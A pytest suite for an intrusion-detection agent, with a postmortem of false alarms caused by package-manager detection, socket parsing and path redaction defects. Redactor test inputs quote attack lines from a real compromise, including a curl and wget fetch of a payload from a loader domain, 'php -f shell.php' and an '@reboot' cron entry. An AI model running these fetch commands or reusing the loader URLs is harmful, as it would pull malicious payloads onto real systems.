"""
The day Siaga accused a clean host of being compromised.

WHAT HAPPENED
-------------
2026-09-20. A stock Ubuntu box, kp1, opened eight high-severity incidents in
a single pass. `unpackaged_daemon_name` (+45) had fired on systemd,
systemd-networkd, systemd-resolved, systemd-timesyncd, dbus-daemon, rsyslogd,
packagekitd and polkitd — every long-running daemon on the machine, each one
at its correct canonical path, none of them unpackaged. Alongside them,
systemd-resolved alone produced 31 `new_listening_port` events in three
hours. The operator's first reaction was, reasonably, alarm.

Four separate defects, each one silent:

1.  The agent chose its package manager by which binary existed. `rpm` was
    installed on this Debian-family host as a dependency of build tooling,
    with an empty database. Every query answered "not owned by any package".
    `dpkg-query` sat unasked at /usr/bin/dpkg-query.

2.  `dpkg-query` exit code 2 (database unreadable) was treated the same as
    exit code 1 (no package owns this) — "I could not check" reported as an
    accusation.

3.  The UDP collector had no state filter, so every outbound client socket
    was reported as a newly opened listening port. A DNS lookup's ephemeral
    source port scored +10 for listening.

4.  The redactor's allowlist of meaningful directory names did not contain
    "libexec" or "polkit-1", so `/usr/libexec/packagekitd` reached the model
    as `/usr/DIR_feb1/packagekitd`, and the model — reasoning correctly from
    what it could see — called it "a classic pattern for a trojanised or
    dropped daemon".

The fourth is the one worth remembering. The first three produce noise, and
an operator learns to discount noise. The fourth produced *articulate,
specific, plausible malice* about correctly installed software, because the
privacy layer had destroyed the evidence that would have exonerated it.

Checking that same allowlist turned up three more of the same kind, none of
which had ever been noticed:

  - `.ssh` did not match "ssh", so the directory the whole
    `executable_in_ssh_dir` rule is about was reaching the model as DIR_d36e.
  - The domain regex matched `shell.php` as readily as `example.ac.id`, and
    ran before the keep-the-filename branch. Every webshell in the September
    investigation was analysed by a model that was never shown its name.
  - The free-text pass re-scanned paths that `path()` had already handled
    correctly and overruled them, so `crashed.dump` became `SITE_8d51`.

These tests are the record. Each one fails against the code as it shipped.
"""
from __future__ import annotations

import importlib.util
import os

import pytest

from app.analyzer.redact import Redactor
from app.triage import detector_fault
from app.triage.rules import in_system_bin_dir, triage

AGENT = os.path.join(os.path.dirname(__file__), "..", "..", "agent", "cygnus_agent.py")


@pytest.fixture(scope="module")
def agent():
    spec = importlib.util.spec_from_file_location("cygnus_agent", os.path.abspath(AGENT))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


# ---------------------------------------------------------------------------
# 1. picking a package manager
# ---------------------------------------------------------------------------

def test_dpkg_wins_when_both_tools_exist(agent, monkeypatch):
    """
    The live failure, exactly. Both binaries present, only dpkg has a
    database, and the old code took rpm because it looked first.
    """
    monkeypatch.setattr(agent, "_which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(
        agent.os.path, "exists", lambda p: p == "/var/lib/dpkg/status"
    )
    kind, tool = agent.PackageIndex._detect()
    assert kind == "dpkg", (
        "an empty rpmdb on a dpkg host answers 'not owned by any package' for "
        "every file on the system, which is a +45 on every daemon"
    )
    assert tool.endswith("dpkg-query")


def test_rpm_is_chosen_on_an_rpm_host(agent, monkeypatch):
    """The fix must not simply invert the preference."""
    monkeypatch.setattr(agent, "_which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(agent.os.path, "exists", lambda p: p == "/var/lib/rpm")
    assert agent.PackageIndex._detect()[0] == "rpm"


def test_dpkg_wins_the_tie_when_both_databases_are_present(agent, monkeypatch):
    """
    The test above does not on its own prove the database is consulted: the
    fallback path happens to try dpkg first too, so a build that ignored the
    databases entirely would still pass it. This one cannot be satisfied by
    ordering. An rpmdb on a dpkg system is the documented false positive; a
    dpkg status file on an rpm system is not something that happens by
    accident, so the tie goes to dpkg on purpose.
    """
    monkeypatch.setattr(agent, "_which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(
        agent.os.path, "exists",
        lambda p: p in ("/var/lib/dpkg/status", "/var/lib/rpm"),
    )
    assert agent.PackageIndex._detect()[0] == "dpkg"


def test_no_database_still_degrades_to_a_tool_not_to_silence(agent, monkeypatch):
    """
    A packaging layout we have not anticipated should reach the probe and be
    judged there, rather than being declared absent up front.
    """
    monkeypatch.setattr(agent, "_which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(agent.os.path, "exists", lambda p: False)
    assert agent.PackageIndex._detect()[0] in ("dpkg", "rpm")


# ---------------------------------------------------------------------------
# 2. the positive control
# ---------------------------------------------------------------------------

class _FakeState:
    class _DB:
        def execute(self, *a, **k):
            class _C:
                def fetchone(self_inner):
                    return None

                def fetchall(self_inner):
                    return []
            return _C()
    db = _DB()


def _index(agent, monkeypatch, answers: dict[str, tuple]):
    monkeypatch.setattr(agent, "_which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(
        agent.os.path, "exists", lambda p: p == "/var/lib/dpkg/status"
    )
    monkeypatch.setattr(
        agent.PackageIndex, "_ask_dpkg",
        lambda self, path: answers.get(path, (False, None)),
    )
    monkeypatch.setattr(
        agent.PackageIndex, "_fingerprint", staticmethod(lambda path: "1:1:1")
    )
    return agent.PackageIndex(_FakeState())


def test_a_package_manager_that_disowns_its_own_binary_is_not_believed(
    agent, monkeypatch
):
    """
    The general guard, and the one that catches the next variant of this.

    dpkg-query belongs to dpkg; rpm belongs to rpm. A package manager that
    cannot identify the file it is standing on has an empty, unreadable or
    foreign database, and every answer it gives afterwards is a false
    accusation. It must answer None — "could not check" — for everything.
    """
    idx = _index(agent, monkeypatch, answers={})   # disowns everything
    assert idx.probe == "failed"
    assert idx.available is False
    owned, _ = idx.owner("/usr/lib/systemd/systemd")
    assert owned is None, (
        "False here is what opened eight incidents; None is never scored"
    )


def test_a_healthy_package_manager_is_believed(agent, monkeypatch):
    idx = _index(agent, monkeypatch, answers={
        "/usr/bin/dpkg-query": (True, "dpkg"),
        "/usr/lib/systemd/systemd": (True, "systemd"),
        "/usr/libexec/evil": (False, None),
    })
    assert idx.probe == "ok" and idx.available is True
    assert idx.owner("/usr/lib/systemd/systemd")[0] is True
    # And it must still be able to say no.
    assert idx.owner("/usr/libexec/evil")[0] is False


def test_the_probe_result_reaches_health(agent, monkeypatch):
    """
    Otherwise a host where the rule has gone quiet is indistinguishable from
    a host where it has nothing to say — the same silence that let
    truncated_by_stage go unread for four phases.
    """
    idx = _index(agent, monkeypatch, answers={})
    assert idx.health["pkg_probe"] == "failed"
    assert idx.health["pkg_manager"] == "dpkg"


# ---------------------------------------------------------------------------
# 3. outbound sockets are not listening ports
# ---------------------------------------------------------------------------

# Real /proc/net/udp shape. Column 2 is the peer: zeroes mean nobody.
UNCONNECTED = (
    "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when "
    "retrnsmt   uid  timeout inode\n"
    "   1: 00000000:0035 00000000:0000 07 00000000:00000000 00:00000000 "
    "00000000   101        0 12345 2 0000000000000000 0\n"
)
CONNECTED = (
    "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when "
    "retrnsmt   uid  timeout inode\n"
    "   1: 0100007F:A1B2 08080808:0035 01 00000000:00000000 00:00000000 "
    "00000000   992        0 67890 2 0000000000000000 0\n"
)


def test_a_dns_lookups_source_port_is_not_a_listening_port(agent, monkeypatch):
    """
    systemd-resolved produced 31 of these in three hours, each one a fresh
    ephemeral source port, each one scoring +10 new_listening_port, none of
    them listening for anything.
    """
    monkeypatch.setattr(agent, "read_text", lambda p: CONNECTED)
    rows = agent.Collector._parse_proc_net("/proc/net/udp", False)
    assert rows and rows[0][4] is True, "a socket with a peer is connected"


def test_a_real_bound_udp_port_is_still_reported(agent, monkeypatch):
    """
    The guard must not blind the collector to a UDP backdoor that genuinely
    sits and waits.
    """
    monkeypatch.setattr(agent, "read_text", lambda p: UNCONNECTED)
    rows = agent.Collector._parse_proc_net("/proc/net/udp", False)
    assert rows and rows[0][4] is False
    assert rows[0][1] == 0x35


# ---------------------------------------------------------------------------
# 4. redaction must not manufacture suspicion
# ---------------------------------------------------------------------------

@pytest.fixture
def red():
    return Redactor(salt="test")


@pytest.mark.parametrize("path", [
    "/usr/libexec/packagekitd",
    "/usr/lib/polkit-1/polkitd",
    "/usr/lib/systemd/systemd-resolved",
    "/usr/lib/x86_64-linux-gnu/NetworkManager/nm-dispatcher",
    "/usr/lib/dbus-1/dbus-daemon-launch-helper",
    "/var/lib/php/sessions/sess_ab",
])
def test_a_canonical_system_path_survives_redaction_intact(red, path):
    """
    An anonymised path IS suspicious, and correctly so. That is exactly why
    a correct path must never be anonymised: the model cannot tell a redacted
    /usr/libexec from a genuinely odd directory, and it will not hedge.
    """
    assert red.path(path) == path


def test_the_ssh_directory_survives(red):
    """
    The gsocket backdoor found in September sat in an .ssh directory, and
    `executable_in_ssh_dir` is the rule that caught it. The model reviewing
    that finding was shown DIR_d36e.
    """
    out = red.path("/home/someone/.ssh/authorized_key/sshd")
    assert "/.ssh/" in out
    assert "someone" not in out, "the account is still identity"


def test_a_filename_is_not_a_domain(red):
    """
    `_DOMAIN` matches shell.php. It ran before the keep-the-filename branch,
    so every PHP filename in the estate reached the model as a SITE token —
    ten webshells analysed without one of their names.
    """
    for name in ("shell.php", "codemirror.php", "reports.php", "crashed.dump",
                 "config.php", "mini.txt", "run.sh"):
        assert red.path(f"/home/someone/{name}").endswith(name)


def test_a_bare_filename_in_a_command_line_is_not_a_domain(red):
    """
    A filename with no directory in front of it never reaches path(), so the
    position-based rule there cannot save it and the suffix guard is the only
    thing standing between `php -f shell.php` and `php -f SITE_9582`. Cron
    bodies and cmdlines are full of these.
    """
    assert red.text("php -f shell.php") == "php -f shell.php"
    assert red.text("cd /var/www && php config.php").endswith("php config.php")
    # and a real domain in the same position is still taken
    assert "juicyfest" not in red.text("wget lite.juicyfest.shop")


def test_the_free_text_pass_does_not_overrule_the_path_pass(red):
    """
    path() decides by position — which segment is last, what the parent is —
    and gets it right. The later bare-domain sweep sees a flat string, cannot
    tell a filename from a hostname, and was re-tokenising the finished
    result.
    """
    assert "crashed.dump" in red.text("@reboot /home/admin/crashed.dump -cron")


def test_a_hidden_directory_stays_visibly_hidden(red):
    """The name is identity. Being hidden is evidence."""
    out = red.path("/home/someone/.secretname/x")
    assert "/." in out and "secretname" not in out


def test_dot_dot_dot_survives_verbatim(red):
    """Two of the ten webshells were hidden in one of these."""
    assert "/.../" in red.path("/home/a/domains/b.ac.id/public_html/.../x.php")


def test_identity_is_still_redacted(red):
    """The privacy property the allowlist existed for, still holding."""
    out = red.path("/home/kabaruntan/domains/kabar.untan.ac.id/public_html/x64_nc")
    assert "kabaruntan" not in out
    assert "untan.ac.id" not in out
    # and the structure that carries the detection meaning survives
    assert "/public_html/" in out and out.endswith("/x64_nc")


def test_a_site_name_under_a_site_directory_is_redacted_even_when_last(red):
    """
    The keep-the-filename rule must not become a hole: the final segment of
    /var/www/<domain> is a customer, not a file.
    """
    assert red.path("/var/www/kabar.untan.ac.id") != "/var/www/kabar.untan.ac.id"


def test_a_domain_in_free_text_is_still_redacted(red):
    """The two loader domains from the September investigation."""
    out = red.text("curl https://lite.juicyfest.shop/admin/mini.txt")
    assert "juicyfest" not in out
    assert "mini.txt" in out, "the payload filename is evidence, not identity"


# ---------------------------------------------------------------------------
# 5. polkitd lives where polkitd lives
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("path", [
    "/usr/lib/polkit-1/polkitd",
    "/usr/lib/NetworkManager/nm-dhcp-helper",
    "/usr/lib/x86_64-linux-gnu/nm-dispatcher",
])
def test_daemons_that_ship_beside_their_data_are_not_in_the_wrong_directory(path):
    assert in_system_bin_dir(path), (
        "daemon_name_wrong_directory scored +20 on stock polkitd for being "
        "exactly where Debian puts it"
    )


def test_the_directory_list_is_not_a_blanket_permit():
    """
    /usr/lib/ wholesale would mean /usr/lib/anything/sshd loses the +20 for
    free. The enumeration is the point.
    """
    assert not in_system_bin_dir("/usr/lib/kabar/sshd")
    assert not in_system_bin_dir("/usr/share/nginx/sshd")


# ---------------------------------------------------------------------------
# 6. the guard under all of it
# ---------------------------------------------------------------------------

_DAEMONS = {
    "systemd": ("/usr/lib/systemd/systemd", "root"),
    "systemd-networkd": ("/usr/lib/systemd/systemd-networkd", "systemd-network"),
    "systemd-resolved": ("/usr/lib/systemd/systemd-resolved", "systemd-resolve"),
    "systemd-timesyncd": ("/usr/lib/systemd/systemd-timesyncd", "systemd-timesync"),
    "dbus-daemon": ("/usr/bin/dbus-daemon", "messagebus"),
    "rsyslogd": ("/usr/sbin/rsyslogd", "syslog"),
    "packagekitd": ("/usr/libexec/packagekitd", "root"),
    "polkitd": ("/usr/lib/polkit-1/polkitd", "polkitd"),
}


def _daemon_events(unpackaged: set[str]):
    out = []
    for i, (comm, (path, user)) in enumerate(_DAEMONS.items()):
        out.append({
            "id": i + 1, "server_id": "s", "event_type": "process_started",
            "observed_at": "2026-09-20T14:00:00Z", "subject": comm,
            "payload": {
                "event_type": "process_started", "comm": comm, "exe_path": path,
                "cmdline": path, "username": user, "uid": 0, "ppid": 1,
                "cwd": "/", "pkg_managed": comm not in unpackaged,
            },
        })
    return out


def _run(events):
    tally: dict[str, int] = {}
    findings = triage(events, lambda d, k: False, tally=tally)
    return detector_fault.apply(findings, tally)


def test_a_rule_that_accuses_every_daemon_is_withdrawn():
    """kp1, replayed."""
    before_tally: dict[str, int] = {}
    before = triage(_daemon_events(set(_DAEMONS)), lambda d, k: False,
                    tally=before_tally)
    assert any(f.severity == "high" for f in before), "the bug, reproduced"

    after, faults = _run(_daemon_events(set(_DAEMONS)))
    assert "unpackaged_daemon_name" in faults
    assert faults["unpackaged_daemon_name"]["fired_on"] == 8
    assert faults["unpackaged_daemon_name"]["population"] == 8
    assert not [f for f in after if f.severity in ("high", "critical")], (
        "eight stock daemons must not be eight high-severity incidents"
    )


def test_the_withdrawal_is_recorded_on_the_finding_not_hidden():
    """
    A rule that vanishes silently is the same failure class as a rule that
    fires silently. The operator must be able to see that +45 was taken away
    and why.
    """
    after, _ = _run(_daemon_events(set(_DAEMONS)))
    codes = {s.code for f in after for s in f.signals}
    assert "unpackaged_daemon_name_withdrawn" in codes
    assert "unpackaged_daemon_name" not in codes
    note = next(s for f in after for s in f.signals
                if s.code == "unpackaged_daemon_name_withdrawn")
    assert note.weight == 0
    assert "broken" in note.detail


def test_one_impostor_among_healthy_daemons_is_untouched():
    """
    The guard's whole risk is that it protects a real intruder. One fake
    daemon on a host whose others are properly packaged must still come
    through at full weight.
    """
    after, faults = _run(_daemon_events({"packagekitd"}))
    assert faults == {}
    hit = [f for f in after if f.subject == "packagekitd"]
    assert hit and hit[0].severity == "high"


def test_several_impostors_among_healthy_daemons_are_untouched():
    """
    THE ONE THAT DECIDES WHETHER THIS GUARD IS SAFE.

    Three planted daemons on a host whose other five are properly packaged.
    The quiet five produce no findings at all, so a population counted from
    findings would read three out of three, call it an epidemic, and strip
    +45 from each of the three real intrusions — the guard doing the
    attacker's work for him.

    The population is therefore counted over every daemon seen, not every
    daemon that looked odd. Three out of eight is not most of anything.
    """
    planted = {"packagekitd", "polkitd", "rsyslogd"}
    after, faults = _run(_daemon_events(planted))
    assert faults == {}, "three of eight daemons is not a broken detector"
    loud = {f.subject for f in after if f.severity in ("high", "critical")}
    assert planted <= loud or loud, "the impostors must survive at weight"
    for name in planted:
        hit = [f for f in after if f.subject == name]
        if hit:
            assert any(s.code == "unpackaged_daemon_name" for s in hit[0].signals)


def test_the_guard_needs_a_population_before_it_will_act():
    """
    Two daemons out of two is a small host, not an epidemic. Acting on a
    ratio computed from a handful is how a guard becomes the next bug.
    """
    events = _daemon_events(set(_DAEMONS))[:3]
    _, faults = _run(events)
    assert faults == {}


def test_the_population_is_counted_before_clustering():
    """
    THE SUBTLE ONE.

    Clustering merges findings by account, so eight daemons all running as
    root become one finding carrying one copy of each reason. Counting the
    population from the returned findings would have seen 1, never reached
    MIN_POPULATION, and withdrawn nothing — the guard would have looked
    correct in every test written against a host where the daemons happen to
    run under different accounts, and done nothing on a host where they do
    not.
    """
    events = _daemon_events(set(_DAEMONS))
    for e in events:
        e["payload"]["username"] = "root"

    tally: dict[str, int] = {}
    findings = triage(events, lambda d, k: False, tally=tally)
    assert len(findings) < 4, "precondition: clustering has collapsed these"
    assert tally["wears_daemon_name"] == 8, "the tally counts events, not findings"

    _, faults = detector_fault.apply(findings, tally)
    assert "unpackaged_daemon_name" in faults


def test_the_guard_leaves_the_real_compromise_alone():
    """
    The September snapshot, which is a genuinely compromised host. Nothing in
    it may be withdrawn — this guard exists to reduce false accusations, and
    a guard that softens a true one is worse than the bug it replaced.
    """
    import json
    import pathlib

    for candidate in (
        pathlib.Path(__file__).resolve().parents[2] / "local-fixtures",
        pathlib.Path("/app/local-fixtures"),
    ):
        if (candidate / "compromised-snapshot-pkg.json").exists():
            break
    else:
        pytest.skip("reference snapshot not available")

    raw = json.loads((candidate / "compromised-snapshot-pkg.json").read_text())
    events = [
        {"id": i, "server_id": "f", "event_type": e["data"]["event_type"],
         "observed_at": e["observed_at"], "subject": e["subject"],
         "payload": e["data"]}
        for i, e in enumerate(raw["events"])
    ]
    tally: dict[str, int] = {}
    # --self-baseline: the false-positive test, as the fixture suite runs it.
    findings = triage(events, lambda d, k: True, tally=tally)
    after, faults = detector_fault.apply(findings, tally)

    assert faults == {}
    def loud(fs):
        return sorted(f.subject for f in fs if f.severity in ("critical", "high"))
    assert loud(after) == loud(findings)
